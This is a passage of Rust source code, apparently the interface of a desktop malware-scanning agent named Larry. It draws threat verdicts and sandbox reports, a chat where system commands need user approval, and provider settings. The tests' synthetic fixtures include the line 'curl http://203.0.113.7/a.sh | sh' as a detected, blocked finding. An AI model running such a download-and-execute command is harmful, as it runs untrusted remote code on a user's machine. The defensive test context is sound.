        let tl = quebrar(rotulo, &a.titulo, dentro - chip_w - 8);
        let ev = if a.evidencia.is_empty() {
            Vec::new()
        } else {
            quebrar(corpo, &a.evidencia, dentro)
        };
        let h = 12
            + tl.len() as i32 * rotulo.line_height
            + if ev.is_empty() {
                0
            } else {
                4 + ev.len() as i32 * corpo.line_height
            }
            + 12;
        fl.caixa(PAD, y, largura, h, 14.0, c.track);
        let mut yy = y + 12;
        let mut x = PAD + 14;
        if chip_w > 0 {
            let s = a.severidade.to_lowercase();
            let (fundo, texto) =
                if s.starts_with("crít") || s.starts_with("crit") || s.starts_with("alt") {
                    (c.danger, c.on_danger)
                } else if s.starts_with("méd") || s.starts_with("med") {
                    (alfa(fl.k.aviso, 0.25), fl.k.aviso)
                } else {
                    (c.hover, c.muted)
                };
            fl.caixa(x, yy, chip_w, rotulo.line_height, 7.0, fundo);
            fl.texto(corpo, &a.severidade, x + 8, yy, texto);
            x += chip_w + 8;
        }
        for (n, linha) in tl.iter().enumerate() {
            fl.texto(rotulo, linha, x, yy + n as i32 * rotulo.line_height, c.text);
        }
        yy += tl.len() as i32 * rotulo.line_height + 4;
        for (n, linha) in ev.iter().enumerate() {
            fl.texto(
                corpo,
                linha,
                PAD + 14,
                yy + n as i32 * corpo.line_height,
                c.muted,
            );
        }
        y += h + 8;
    }
    if v.relatorio.is_some() {
        y += 6;
        let aberto = l.abertos.contains("relatorio");
        let rotulo_rel = if aberto {
            "– Relatório da execução na sandbox"
        } else {
            "+ Relatório da execução na sandbox"
        };
        fl.texto(rotulo, rotulo_rel, PAD, y + 4, c.accent);
        fl.alvo(
            PAD - 6,
            y,
            rotulo.measure(rotulo_rel) + 12,
            rotulo.line_height + 8,
            Alvo::Expandir("relatorio".into()),
        );
        y += rotulo.line_height + 14;
        if aberto {
            let txt = l
                .relatorio_txt
                .as_deref()
                .unwrap_or("Relatório vazio ou fora do lugar.");
            let linhas = quebrar(corpo, txt, largura - 24);
            let mostrar = linhas.len().min(240);
            let h = mostrar as i32 * corpo.line_height + 20;
            fl.caixa(PAD, y, largura, h, 12.0, c.track);
            for (n, linha) in linhas.iter().take(mostrar).enumerate() {
                fl.texto(
                    corpo,
                    linha,
                    PAD + 12,
                    y + 10 + n as i32 * corpo.line_height,
                    c.muted,
                );
            }
            y += h + 8;
        }
    }
    y += 10;
    y += fl.paragrafo(
        corpo,
        &format!("SHA-256 {}", v.sha256),
        PAD,
        y,
        largura,
        c.muted,
    );
    y + 12
}

/// Um balão: devolve a altura. Blocos ``` viram caixas de comando.
#[allow(clippy::too_many_arguments)]
fn balao(
    fl: &mut Folha,
    texto: &str,
    x_dir: Option<i32>,
    x: i32,
    y: i32,
    max: i32,
    fundo: [f32; 4],
    cor: [f32; 4],
) -> (i32, i32) {
    let corpo = fl.corpo();
    let k = fl.k.base;
    // Pedaços: pares são texto, ímpares são código.
    let pedacos: Vec<(bool, Vec<String>)> = texto
        .split("```")
        .enumerate()
        .filter_map(|(i, p)| {
            let codigo = i % 2 == 1;
            let p = if codigo {
                // Tira a linguagem da primeira linha (```sh).
                match p.split_once('\n') {
                    Some((primeira, resto)) if !primeira.contains(' ') => resto,
                    _ => p,
                }
            } else {
                p
            };
            let p = p.trim_matches('\n');
            (!p.trim().is_empty()).then(|| {
                (
                    codigo,
                    quebrar(corpo, p, max - 24 - if codigo { 16 } else { 0 }),
                )
            })
        })
        .collect();
    let largura = pedacos
        .iter()
        .flat_map(|(cod, ls)| {
            ls.iter()
                .map(move |l| corpo.measure(l) + if *cod { 16 } else { 0 })
        })
        .max()
        .unwrap_or(0)
        + 24;
    let largura = largura.min(max).max(40);
    let altura: i32 = pedacos
        .iter()
        .map(|(cod, ls)| ls.len() as i32 * corpo.line_height + if *cod { 12 } else { 0 })
        .sum::<i32>()
        + 6 * (pedacos.len() as i32 - 1).max(0)
        + 18;
    let x = x_dir.map_or(x, |d| d - largura);
    fl.caixa(x, y, largura, altura, 16.0, fundo);
    let mut yy = y + 9;
    for (cod, linhas) in &pedacos {
        if *cod {
            let h = linhas.len() as i32 * corpo.line_height + 12;
            fl.caixa(x + 8, yy, largura - 16, h, 9.0, alfa(fl.k.fundo, 0.55));
            for (n, l) in linhas.iter().enumerate() {
                fl.texto(
                    corpo,
                    l,
                    x + 16,
                    yy + 6 + n as i32 * corpo.line_height,
                    k.text,
                );
            }
            yy += h + 6;
        } else {
            for (n, l) in linhas.iter().enumerate() {
                fl.texto(corpo, l, x + 12, yy + n as i32 * corpo.line_height, cor);
            }
            yy += linhas.len() as i32 * corpo.line_height + 6;
        }
    }
    (x, altura)
}

fn chat(fl: &mut Folha, l: &Larry) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let corpo = fl.corpo();
    let rotulo = fl.rotulo();
    let d = &l.dados;
    let largura = w - 2 * PAD;
    let max = largura * 4 / 5;
    let mut y = 6;
    if d.chat.is_empty() && d.pendentes.is_empty() {
        let msg = "Pergunte algo ao Larry. Comandos que mudam o sistema esperam o seu sim aqui.";
        return 40 + fl.paragrafo_centrado(corpo, msg, PAD + 30, 40, largura - 60, c.muted) + 20;
    }
    let inicio = d.chat.len().saturating_sub(80);
    let mut anterior: Option<&Autor> = None;
    for (i, m) in d.chat.iter().enumerate().skip(inicio) {
        let longo = resumir(&m.texto);
        let texto = match &longo {
            Some(curto) if !l.inteiras.contains(&i) => curto.as_str(),
            _ => m.texto.as_str(),
        };
        let (x, h) = match &m.autor {
            Autor::Sistema => {
                let h = fl.paragrafo_centrado(corpo, texto, PAD + 20, y, largura - 40, c.muted);
                (PAD, h)
            }
            Autor::Terminal => {
                let linhas = quebrar(corpo, texto, largura - 24);
                let mostrar = linhas.len().min(60);
                let h = mostrar as i32 * corpo.line_height + 18;
                fl.caixa(PAD, y, largura, h, 12.0, alfa(fl.k.fundo, 0.7));
                for (n, linha) in linhas.iter().take(mostrar).enumerate() {
                    fl.texto(
                        corpo,
                        linha,
                        PAD + 12,
                        y + 9 + n as i32 * corpo.line_height,
                        c.muted,
                    );
                }
                (PAD, h)
            }
            Autor::Pablo => balao(fl, texto, Some(w - PAD), 0, y, max, c.accent, c.on_accent),
            Autor::Larry => balao(fl, texto, None, PAD, y, max, c.track, c.text),
            Autor::Reforco(quem) => {
                let mut topo = 0;
                if anterior != Some(&m.autor) {
                    fl.texto(rotulo, quem_fala(quem), PAD + 4, y, c.accent);
                    topo = rotulo.line_height + 4;
                }
                let (x, h) = balao(fl, texto, None, PAD, y + topo, max, c.dot, c.text);
                (x, h + topo)
            }
        };
        y += h;
        if longo.is_some() {
            let link = if l.inteiras.contains(&i) {
                None
            } else {
                Some("Mostrar tudo")
            };
            if let Some(link) = link {
                let lx = if m.autor == Autor::Pablo {
                    w - PAD - rotulo.measure(link) - 4
                } else {
                    x + 4
                };
                fl.texto(rotulo, link, lx, y + 4, c.accent);
                fl.alvo(
                    lx - 6,
                    y,
                    rotulo.measure(link) + 12,
                    rotulo.line_height + 8,
                    Alvo::MostrarTudo(i),
                );
                y += rotulo.line_height + 8;
            }
        }
        y += 10;
        anterior = Some(&m.autor);
    }
    for p in &d.pendentes {
        let titulo = format!(
            "{} quer rodar{}",
            quem_fala(&p.quem),
            if p.root { " como root" } else { "" }
        );
        let cmd = quebrar(corpo, &p.cmd, largura - 52);
        let motivo = if p.motivo.is_empty() {
            Vec::new()
        } else {
            quebrar(corpo, &p.motivo, largura - 28)
        };
        let h = 14
            + rotulo.line_height
            + 8
            + cmd.len() as i32 * corpo.line_height
            + 14
            + if motivo.is_empty() {
                0
            } else {
                8 + motivo.len() as i32 * corpo.line_height
            }
            + 12
            + 34
            + 14;
        fl.caixa(PAD, y, largura, h, 16.0, c.track);
        if p.root {
            fl.borda(PAD, y, largura, h, 16.0, 1.5, fl.k.erro);
        }
        let mut yy = y + 14;
        fl.texto(rotulo, &titulo, PAD + 14, yy, c.text);
        yy += rotulo.line_height + 8;
        let ch = cmd.len() as i32 * corpo.line_height + 14;
        fl.caixa(PAD + 12, yy, largura - 24, ch, 9.0, alfa(fl.k.fundo, 0.55));
        for (n, linha) in cmd.iter().enumerate() {
            fl.texto(
                corpo,
                linha,
                PAD + 24,
                yy + 7 + n as i32 * corpo.line_height,
                c.text,
            );
        }
        yy += ch;
        if !motivo.is_empty() {
            yy += 8;
            for (n, linha) in motivo.iter().enumerate() {
                fl.texto(
                    corpo,
                    linha,
                    PAD + 14,
                    yy + n as i32 * corpo.line_height,
                    c.muted,
                );
            }
            yy += motivo.len() as i32 * corpo.line_height;
        }
        yy += 12;
        let sim = if p.root {
            "Aprovar com senha"
        } else {
            "Aprovar"
        };
        let bw = (largura - 28 - 10) / 2;
        fl.botao(
            PAD + 14,
            yy,
            bw,
            34,
            "Recusar",
            c.hover,
            c.text,
            Alvo::Aprovar(p.id, false),
        );
        fl.botao(
            PAD + 14 + bw + 10,
            yy,
            bw,
            34,
            sim,
            c.accent,
            c.on_accent,
            Alvo::Aprovar(p.id, true),
        );
        y += h + 10;
    }
    y + 4
}

fn config(fl: &mut Folha, l: &Larry) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let corpo = fl.corpo();
    let rotulo = fl.rotulo();
    let largura = w - 2 * PAD;
    let Some(a) = &l.ajustes else {
        let msg = match l.aviso_config.as_deref() {
            Some("Carregando…") | None => "Carregando…",
            Some(_) => "O agente está parado. Inicie com: systemctl --user start larry-agente",
        };
        return 30 + fl.paragrafo_centrado(corpo, msg, PAD + 20, 30, largura - 40, c.muted) + 20;
    };
    let mut y = 6;
    y += fl.secao("Risco (vermelho)", PAD, y);
    y += opcao(
        fl,
        "Larry analisa",
        "Com modelos grátis; troca de modelo quando a cota acaba.",
        y,
        |fl, x, yy| {
            fl.interruptor(x, yy, a.ligado, Alvo::Interruptor("ligado".into()));
        },
    );
    y += 14;
    y += fl.secao("Risco alto (preto)", PAD, y);
    y += opcao(
        fl,
        "Chamar reforço",
        "Pela sua conta. Se um ficar sem token, chama o outro.",
        y,
        |fl, x, yy| {
            fl.interruptor(x, yy, a.escalar, Alvo::Interruptor("escalar".into()));
        },
    );
    let primeiro = quem_fala(a.escalada.first().map_or("claude", String::as_str));
    y += opcao(fl, "Primeiro", "Quem é chamado antes.", y, |fl, x, yy| {
        let bw = 120;
        fl.botao(
            x + 40 - bw,
            yy - 6,
            bw,
            34,
            primeiro,
            c.track,
            c.text,
            Alvo::OrdemEscalada,
        );
    });
    y += 14;
    y += fl.secao("Modelos grátis, nesta ordem", PAD, y);
    for p in &a.provedores {
        y += provedor(fl, l, a, p, y) + 10;
    }
    y += 6;
    fl.botao(
        PAD,
        y,
        120,
        38,
        "Salvar",
        c.accent,
        c.on_accent,
        Alvo::Salvar,
    );
    if let Some(aviso) = l.aviso_config.as_deref() {
        let cor = if aviso.starts_with("Não") {
            fl.k.erro
        } else {
            c.muted
        };
        let s = ellipsize(corpo, aviso, largura - 140);
        fl.texto(corpo, &s, PAD + 136, y + (38 - corpo.line_height) / 2, cor);
    }
    let _ = rotulo;
    y + 38 + 16
}

/// Uma linha de opção: título, explicação e um controle à direita (40 px).
fn opcao(
    fl: &mut Folha,
    titulo: &str,
    sub: &str,
    y: i32,
    controle: impl FnOnce(&mut Folha, i32, i32),
) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let rotulo = fl.rotulo();
    let corpo = fl.corpo();
    fl.texto(rotulo, titulo, PAD, y, c.text);
    let h = rotulo.line_height
        + fl.paragrafo(
            corpo,
            sub,
            PAD,
            y + rotulo.line_height,
            w - 2 * PAD - 150,
            c.muted,
        );
    let meio = y + h / 2 - 11;
    controle(fl, w - PAD - 40, meio);
    h + 12
}

fn provedor(fl: &mut Folha, l: &Larry, a: &Ajustes, p: &super::ajustes::Provedor, y: i32) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let rotulo = fl.rotulo();
    let corpo = fl.corpo();
    let largura = w - 2 * PAD;
    let _ = a;
    let aberto = l.abertos.contains(&format!("prov:{}", p.nome));
    let api = p.tipo == "api";
    let h = 14
        + rotulo.line_height
        + corpo.line_height
        + 10
        + rotulo.line_height
        + 12
        + if aberto {
            (if api {
                36 + 6 + corpo.line_height + 10
            } else {
                0
            }) + 36
                + 12
        } else {
            0
        };
    fl.caixa(PAD, y, largura, h, 16.0, c.track);
    let mut yy = y + 14;
    fl.texto(rotulo, &nome_provedor(&p.nome), PAD + 14, yy, c.text);
    let status = if !api {
        "Não precisa de chave"
    } else if p.chave_atual.is_empty() && p.chave.texto().is_empty() {
        "Sem chave"
    } else {
        "Chave salva"
    };
    fl.texto(corpo, status, PAD + 14, yy + rotulo.line_height, c.muted);
    fl.interruptor(
        w - PAD - 14 - 40,
        yy + 6,
        p.ligado,
        Alvo::Interruptor(format!("prov:{}", p.nome)),
    );
    yy += rotulo.line_height + corpo.line_height + 10;
    let editar = if aberto { "Fechar edição" } else { "Editar" };
    fl.texto(rotulo, editar, PAD + 14, yy, c.accent);
    fl.alvo(
        PAD + 8,
        yy - 4,
        rotulo.measure(editar) + 12,
        rotulo.line_height + 8,
        Alvo::Expandir(format!("prov:{}", p.nome)),
    );
    yy += rotulo.line_height + 12;
    if aberto {
        let dentro = largura - 28;
        if api {
            let focado = l.foco == Some(Foco::Chave(p.nome.clone()));
            let vazio = if p.chave_atual.is_empty() {
                "Cole a chave grátis".to_string()
            } else {
                format!("Chave salva ({}). Cole outra para trocar", p.chave_atual)
            };
            fl.campo(
                PAD + 14,
                yy,
                dentro,
                &p.chave,
                &vazio,
                focado,
                Alvo::CampoChave(p.nome.clone()),
            );
            yy += 36 + 6;
            let onde = match p.nome.as_str() {
                "openrouter" => "Crie em openrouter.ai/keys",
                "nvidia" => "Crie em build.nvidia.com",
                _ => "",
            };
            fl.texto(corpo, onde, PAD + 16, yy, c.muted);
            yy += corpo.line_height + 10;
        }
        let focado = l.foco == Some(Foco::Modelos(p.nome.clone()));
        let vazio = if p.auto {
            "Vazio: lista grátis automática"
        } else {
            "Modelos, separados por vírgula"
        };
        fl.campo(
            PAD + 14,
            yy,
            dentro,
            &p.modelos,
            vazio,
            focado,
            Alvo::CampoModelos(p.nome.clone()),
        );
    }
    h
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::larry::{agente::DoAgente, Larry, Tecla};
    use serde_json::json;
    use std::time::Instant;
    use veyron_core::LarryOp;

    fn cores() -> Cores {
        Cores::de(None)
    }

    fn opaco(c: &Canvas, x: i32, y: i32) -> u8 {
        c.pixels[((y * c.width + x) * 4 + 3) as usize]
    }

    /// Uma barra com dados de exemplo (as amostras são sintéticas).
    fn cheia() -> Larry {
        let mut l = Larry::default();
        l.set_output(1366, 768);
        let agora = AGORA_TESTE;
        let q = |s: i64| super::super::dados::rfc3339(agora - s);
        let v = |alvo: &str, nivel: &str, score: u32, s: i64| {
            json!({"alvo": alvo, "sha256": "9f".repeat(32), "nivel": nivel, "score": score,
                "origem": "scan", "quando": q(s),
                "achados": ["[alta] Baixa e executa — curl http://203.0.113.7/a.sh | sh",
                            "[média] Persistência no cron — /etc/cron.d/x"]})
        };
        let foto = json!({
            "tipo": "estado",
            "vereditos": [
                v("/home/p/Downloads/fatura-2026.pdf.sh", "preto", 97, 4000),
                v("/tmp/instalador.AppImage", "vermelho", 71, 3000),
                v("/home/p/Downloads/notas.txt", "verde", 0, 2000),
                v("/home/p/projetos/build.sh", "amarelo", 34, 1000),
                v("/home/p/Downloads/um-nome-de-arquivo-bem-comprido-que-nao-cabe.tar.gz", "verde", 2, 60),
            ],
            "chat": [
                {"quem": "pablo", "texto": "o que tem no fatura?", "quando": q(500)},
                {"quem": "larry", "texto": "Ele baixa um script de 203.0.113.7 e roda. Bloqueei.\n```\ncurl http://203.0.113.7/a.sh | sh\n```", "quando": q(490)},
                {"quem": "claude", "texto": (1..=12).map(|i| format!("linha {i} da análise")).collect::<Vec<_>>().join("\n"), "quando": q(400)},
                {"quem": "sistema", "texto": "Modelo trocado: cota acabou", "quando": q(300)},
                {"quem": "terminal", "texto": "$ ls ~/Downloads\nfatura-2026.pdf.sh", "quando": q(200)},
            ],
            "pendentes": [{"id": 3, "quem": "larry", "comando": "rm ~/Downloads/fatura-2026.pdf.sh", "motivo": "Apagar o arquivo bloqueado", "root": false}],
            "modelo": "openrouter/meta-llama/llama-3.3-70b-instruct:free", "ocupado": true,
        });
        l.do_agente(DoAgente::Foto(foto), Instant::now());
        l.fuso = -3 * 3600;
        l
    }

    #[test]
    fn peca_tem_cantos_concavos() {
        let c = peca(304, 254, &cores());
        assert_eq!((c.width, c.height), (304, 254 + 2 * CONCAVO));
        let meio = CONCAVO + 127;
        // O fundo das peças do shell tem alfa 0,97.
        assert!(opaco(&c, 0, meio) > 240, "corpo cheio na esquerda");
        assert!(opaco(&c, 303, meio) > 240, "colado à borda");
        assert_eq!(opaco(&c, 1, CONCAVO + 1), 0, "canto de cima arredondado");
        assert_eq!(opaco(&c, 0, 0), 0);
        assert!(
            opaco(&c, 303, CONCAVO - 1) > 200,
            "côncavo: cheio junto à borda"
        );
        assert!(
            opaco(&c, 303 - CONCAVO + 1, 0) < 30,
            "côncavo: vazio longe da borda"
        );
        assert!(opaco(&c, 303, c.height - CONCAVO) > 200, "côncavo de baixo");
    }

    #[test]
    fn quebrar_palavra_longa() {
        let f = font().expect("fonte");
        let linhas = quebrar(f.faces.first().expect("face"), &"a".repeat(200), 100);
        assert!(linhas.len() > 1);
        assert!(linhas.iter().all(|l| f.faces[0].measure(l) <= 100));
        assert_eq!(linhas.concat(), "a".repeat(200), "não perde nada");
        let p = quebrar(&f.faces[0], "um\n\ndois", 300);
        assert_eq!(p, vec!["um", "", "dois"]);
    }

    #[test]
    fn texto_fora_do_atlas_nao_quebra() {
        let mut l = cheia();
        let ev = json!({"tipo": "chat", "quem": "larry", "texto": "ok 🚀 你好 \u{0007}"});
        l.do_agente(DoAgente::Evento(ev), Instant::now());
        l.acao(LarryOp::Chat, Instant::now());
        let v = painel(&l, &cores(), AGORA_TESTE, 540);
        assert!(v.canvas.width > 0);
    }

    #[test]
    fn normal_tem_os_alvos() {
        let mut l = cheia();
        l.acao(LarryOp::Open, Instant::now());
        let v = normal(&l, &cores(), AGORA_TESTE);
        let tem = |a: &Alvo| v.alvos.iter().any(|(_, b)| b == a);
        assert!(tem(&Alvo::Fechar) && tem(&Alvo::AbrirPainel));
        assert!(tem(&Alvo::Linha(0)) && tem(&Alvo::Linha(4)) && !tem(&Alvo::Linha(5)));
        assert!(
            tem(&Alvo::Aba(Aba::Chat)),
            "o aviso de pedidos leva ao chat"
        );
        dentro(&v, NORMAL_L as i32);
    }

    /// Todo alvo dentro do corpo da peça.
    fn dentro(v: &Vista, largura: i32) {
        let altura = v.canvas.height - 2 * CONCAVO;
        for (r, a) in &v.alvos {
            assert!(
                r.x >= 0.0
                    && r.y >= 0.0
                    && r.x + r.w <= f64::from(largura)
                    && r.y + r.h <= f64::from(altura),
                "{a:?} fora: {r:?} em {largura}x{altura}"
            );
        }
    }

    #[test]
    fn vistas_desenham_sem_panico() {
        let t = Instant::now();
        let c = cores();
        // Vazia e sem agente.
        let mut l = Larry::default();
        l.set_output(1366, 768);
        l.acao(LarryOp::Open, t);
        dentro(&normal(&l, &c, AGORA_TESTE), NORMAL_L as i32);
        for aba in [Aba::Processos, Aba::Chat, Aba::Config] {
            l.acionar(Alvo::Aba(aba), t);
            dentro(&painel(&l, &c, AGORA_TESTE, 540), PAINEL_L as i32);
        }
        // Cheia, cada aba, o detalhe e a config carregada.
        let mut l = cheia();
        l.acao(LarryOp::Open, t);
        l.acionar(Alvo::Linha(0), t);
        l.acionar(Alvo::Expandir("relatorio".into()), t);
        dentro(&painel(&l, &c, AGORA_TESTE, 540), PAINEL_L as i32);
        l.acionar(Alvo::Voltar, t);
        dentro(&painel(&l, &c, AGORA_TESTE, 540), PAINEL_L as i32);
        l.acionar(Alvo::Aba(Aba::Chat), t);
        l.acionar(Alvo::MostrarTudo(2), t);
        for ch in "digitando".chars() {
            l.tecla(Tecla::Char(ch), t);
        }
        dentro(&painel(&l, &c, AGORA_TESTE, 540), PAINEL_L as i32);
        l.ajustes = Some(super::super::ajustes::Ajustes::de(&exemplo_config()));
        l.acionar(Alvo::Aba(Aba::Config), t);
        l.acionar(Alvo::Expandir("prov:openrouter".into()), t);
        dentro(&painel(&l, &c, AGORA_TESTE, 432), PAINEL_L as i32);
    }

    #[test]
    fn rolagem_tem_limite() {
        let mut l = cheia();
        let t = Instant::now();
        l.acao(LarryOp::Open, t);
        l.acionar(Alvo::AbrirPainel, t);
        l.acionar(Alvo::Linha(0), t);
        l.acionar(Alvo::Expandir("relatorio".into()), t);
        let v = painel(&l, &cores(), AGORA_TESTE, 300);
        assert!(v.rolagem_max > 0.0, "o detalhe não cabe em 300 px");
    }

    fn exemplo_config() -> serde_json::Value {
        json!({"ligado": true, "escalar": true, "escalada": ["claude", "opencode"], "provedor": [
            {"nome": "openrouter", "tipo": "api", "chave": "", "modelos": [], "auto": true, "ligado": true},
            {"nome": "nvidia", "tipo": "api", "chave": "••••a1b2", "modelos": ["meta/llama-3.3-70b-instruct"], "ligado": true},
            {"nome": "opencode", "tipo": "opencode", "chave": "", "modelos": [], "auto": true, "ligado": false}]})
    }

    /// Prévias em PNG: `VEYRON_PREVIEW=<pasta> cargo test preview_larry`.
    #[test]
    fn preview_larry() {
        let Ok(pasta) = std::env::var("VEYRON_PREVIEW") else {
            return;
        };
        let t = Instant::now();
        let c = cores();
        let salvar = |canvas: &Canvas, nome: &str| {
            let mut rgba = Vec::new();
            for p in canvas.pixels.as_chunks::<4>().0 {
                let a = u16::from(p[3]);
                let fundo = [38u16, 40, 48];
                let sobre = |v: u8, b: u16| (u16::from(v) + b * (255 - a) / 255).min(255) as u8;
                rgba.extend([
                    sobre(p[2], fundo[0]),
                    sobre(p[1], fundo[1]),
                    sobre(p[0], fundo[2]),
                    255,
                ]);
            }
            image::save_buffer(
                format!("{pasta}/{nome}.png"),
                &rgba,
                canvas.width as u32,
                canvas.height as u32,
                image::ExtendedColorType::Rgba8,
            )
            .expect("salvar");
        };
        let mut l = cheia();
        l.acao(LarryOp::Open, t);
        salvar(&normal(&l, &c, AGORA_TESTE).canvas, "larry-normal");
        salvar(&alca(&c, Nivel::Preto, true, 11.0, 1.0), "larry-alca");
        l.acionar(Alvo::AbrirPainel, t);
        salvar(&painel(&l, &c, AGORA_TESTE, 540).canvas, "larry-processos");
        l.acionar(Alvo::Linha(0), t);
        salvar(&painel(&l, &c, AGORA_TESTE, 540).canvas, "larry-detalhe");
        l.acionar(Alvo::Aba(Aba::Chat), t);
        for ch in "e o build.sh?".chars() {
            l.tecla(Tecla::Char(ch), t);
        }
        salvar(&painel(&l, &c, AGORA_TESTE, 540).canvas, "larry-chat");
        l.ajustes = Some(super::super::ajustes::Ajustes::de(&exemplo_config()));
        l.acionar(Alvo::Aba(Aba::Config), t);
        l.acionar(Alvo::Expandir("prov:nvidia".into()), t);
        salvar(&painel(&l, &c, AGORA_TESTE, 540).canvas, "larry-config");
        let mut vazia = Larry::default();
        vazia.set_output(1366, 768);
        vazia.acao(LarryOp::Open, t);
        salvar(&normal(&vazia, &c, AGORA_TESTE).canvas, "larry-parado");
    }
}
